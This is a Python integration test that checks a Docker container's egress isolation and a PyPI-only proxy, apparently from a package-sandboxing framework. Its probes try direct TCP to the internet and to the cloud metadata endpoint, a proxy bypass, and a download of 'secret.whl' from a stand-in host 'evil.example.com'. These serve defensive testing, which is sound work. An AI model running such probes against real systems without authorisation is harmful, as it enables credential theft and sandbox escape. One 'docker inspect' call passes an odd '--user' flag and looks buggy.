#!/usr/bin/env python3
"""Adversarial integration test for Layer B network-layer egress isolation.

Proves that an untrusted package container attached to an `--internal` Docker
network with `--dns=127.0.0.1`:
1. Cannot open direct TCP sockets to external IPs (1.1.1.1:80).
2. Cannot open direct TCP sockets to cloud metadata (169.254.169.254:80).
3. Cannot bypass proxy env vars via direct HTTP (http://example.com).
4. Receives HTTP 403 from the Layer B proxy for non-PyPI hosts (http://evil.example.com).
5. Receives HTTP 403 from the Layer B proxy for HTTPS CONNECT tunnels.
6. Can reach allowlisted PyPI /simple/pip/ through the Layer B proxy (HTTP 200).
"""
from __future__ import annotations

import argparse
import json
import os
import subprocess
import tempfile
import time
import urllib.parse
import uuid
from pathlib import Path
from typing import Any


def verify_isolation_against_proxy(
    container_cli: str,
    image_ref: str,
    internal_network: str,
    proxy_url: str,
    audit_log_path: Path,
    skip_upstream_pypi: bool = False,
) -> dict[str, Any]:
    """Run adversarial network probes from inside a hardened container on `internal_network`."""
    parsed = urllib.parse.urlsplit(proxy_url)
    proxy_host = parsed.hostname or ""
    proxy_port = parsed.port or 18080
    proxy_origin = f"{parsed.scheme}://{parsed.netloc}"

    probe_script = f"""
import json
import os, socket, sys, urllib.error, urllib.request

results = {{}}

# 1. Direct TCP to external IP (must fail)
try:
    with socket.create_connection(("1.1.1.1", 80), timeout=3):
        results["direct_tcp_internet_blocked"] = False
except OSError as exc:
    results["direct_tcp_internet_blocked"] = True
    results["direct_tcp_internet_err"] = repr(exc)

# 2. Direct TCP to cloud metadata endpoint (must fail)
try:
    with socket.create_connection(("169.254.169.254", 80), timeout=3):
        results["direct_tcp_metadata_blocked"] = False
except OSError as exc:
    results["direct_tcp_metadata_blocked"] = True
    results["direct_tcp_metadata_err"] = repr(exc)

# 3. Direct HTTP ignoring proxy env vars (must fail)
try:
    no_proxy_opener = urllib.request.build_opener(urllib.request.ProxyHandler({{}}))
    no_proxy_opener.open("http://example.com/", timeout=3)
    results["direct_http_ignoring_proxy_blocked"] = False
except Exception as exc:
    results["direct_http_ignoring_proxy_blocked"] = True
    results["direct_http_ignoring_proxy_err"] = repr(exc)

# 4. Non-PyPI HTTP through proxy (must return 403)
try:
    proxy_opener = urllib.request.build_opener(urllib.request.ProxyHandler({{"http": {proxy_origin!r}}}))
    proxy_opener.open("http://evil.example.com/secret.whl", timeout=5)
    results["proxy_non_pypi_http_blocked_403"] = False
except urllib.error.HTTPError as exc:
    results["proxy_non_pypi_http_blocked_403"] = (exc.code == 403)
    results["proxy_non_pypi_http_code"] = exc.code
except Exception as exc:
    results["proxy_non_pypi_http_blocked_403"] = False
    results["proxy_non_pypi_http_err"] = repr(exc)

# 5. HTTPS CONNECT tunnel through proxy (must return 403)
try:
    with socket.create_connection(({proxy_host!r}, {proxy_port}), timeout=5) as s:
        s.sendall(b"CONNECT example.com:443 HTTP/1.1\\r\\nHost: example.com:443\\r\\n\\r\\n")
        resp = s.recv(512).decode("latin1", errors="replace")
    results["proxy_connect_tunnel_blocked_403"] = ("403" in resp.splitlines()[0]) if resp else False
    results["proxy_connect_status_line"] = resp.splitlines()[0] if resp else ""
except Exception as exc:
    results["proxy_connect_tunnel_blocked_403"] = False
    results["proxy_connect_err"] = repr(exc)

# 6. Allowlisted PyPI /simple/pip/ through proxy (must return 200 unless skipped)
if {str(skip_upstream_pypi)}:
    results["proxy_pypi_allowlist_succeeds_200"] = True
    results["proxy_pypi_skipped"] = True
else:
    try:
        with urllib.request.urlopen(f"{proxy_origin}/simple/pip/", timeout=15) as resp:
            results["proxy_pypi_allowlist_succeeds_200"] = (resp.status == 200)
            results["proxy_pypi_status"] = resp.status
    except Exception as exc:
        results["proxy_pypi_allowlist_succeeds_200"] = False
        results["proxy_pypi_err"] = repr(exc)

print(json.dumps(results))
"""

    cmd = [
        container_cli, "run", "--rm",
        "--user=65534:65534",
        "--cap-drop=ALL",
        "--security-opt=no-new-privileges",
        "--read-only",
        "--tmpfs=/tmp:rw,nosuid,nodev,size=64m",
        f"--network={internal_network}",
        "--dns=127.0.0.1",
        image_ref,
        "python", "-c", probe_script,
    ]
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=60, check=False)
    if proc.returncode != 0:
        raise RuntimeError(f"Network isolation probe container failed (rc={proc.returncode}): {proc.stderr}")

    probe_results = json.loads(proc.stdout.strip().splitlines()[-1])

    audit_lines = []
    if audit_log_path.exists():
        audit_lines = [json.loads(line) for line in audit_log_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    denied_hosts = {e.get("host") for e in audit_lines if e.get("action") == "network_denied"}
    probe_results["audit_logged_evil_host"] = "evil.example.com" in denied_hosts
    probe_results["audit_logged_connect_host"] = "example.com" in denied_hosts

    required_true = [
        "direct_tcp_internet_blocked",
        "direct_tcp_metadata_blocked",
        "direct_http_ignoring_proxy_blocked",
        "proxy_non_pypi_http_blocked_403",
        "proxy_connect_tunnel_blocked_403",
        "proxy_pypi_allowlist_succeeds_200",
        "audit_logged_evil_host",
        "audit_logged_connect_host",
    ]
    probe_results["all_passed"] = all(bool(probe_results.get(k)) for k in required_true)
    return probe_results


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--container-cli", default="docker")
    ap.add_argument("--image", default="python:3.12-slim")
    ap.add_argument("--output", type=Path, default=None)
    args = ap.parse_args()

    src_dir = Path(__file__).resolve().parents[1] / "src"
    suffix = uuid.uuid4().hex[:8]
    net_name = f"stage2_iso_test_{suffix}"
    proxy_name = f"stage2_iso_proxy_{suffix}"

    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as td:
        td_path = Path(td)
        cache_dir = td_path / "cache"
        audit_dir = td_path / "audit"
        cache_dir.mkdir(parents=True, exist_ok=True)
        audit_dir.mkdir(parents=True, exist_ok=True)
        cache_dir.chmod(0o777)
        audit_dir.chmod(0o777)

        subprocess.run([args.container_cli, "network", "create", "--driver", "bridge", "--internal", net_name], check=True)
        try:
            subprocess.run(
                [
                    args.container_cli, "run", "-d", "--name", proxy_name, "--user", f"{os.getuid()}:{os.getgid()}",
                    "-v", f"{src_dir}:/app/src:ro",
                    "-v", f"{cache_dir}:/cache:rw",
                    "-v", f"{audit_dir}:/audit:rw",
                    "-e", "PYTHONPATH=/app/src",
                    args.image,
                    "python", "-m", "stage2_framework.layer_b_proxy",
                    "--cache-dir", "/cache",
                    "--audit-log", "/audit/proxy_audit.jsonl",
                    "--host", "0.0.0.0",
                    "--port", "18080",
                ],
                check=True,
            )
            subprocess.run([args.container_cli, "network", "connect", net_name, proxy_name], check=True)
            proxy_ip = subprocess.check_output(
                [
                    args.container_cli, "inspect",
                    "-f", f"{{{{(index .NetworkSettings.Networks \"{net_name}\").IPAddress}}}}",
                    proxy_name, "--user", f"{os.getuid()}:{os.getgid()}",
                ],
                text=True,
            ).strip()
            time.sleep(1.0)
            report = verify_isolation_against_proxy(
                container_cli=args.container_cli,
                image_ref=args.image,
                internal_network=net_name,
                proxy_url=f"http://{proxy_ip}:18080/simple/",
                audit_log_path=audit_dir / "proxy_audit.jsonl",
            )
        finally:
            subprocess.run([args.container_cli, "rm", "-f", proxy_name], check=False, capture_output=True)
            subprocess.run([args.container_cli, "network", "rm", net_name], check=False, capture_output=True)

    payload = json.dumps(report, indent=2)
    print(payload)
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(payload + "\n", encoding="utf-8")
    return 0 if report.get("all_passed") else 1


if __name__ == "__main__":
    raise SystemExit(main())

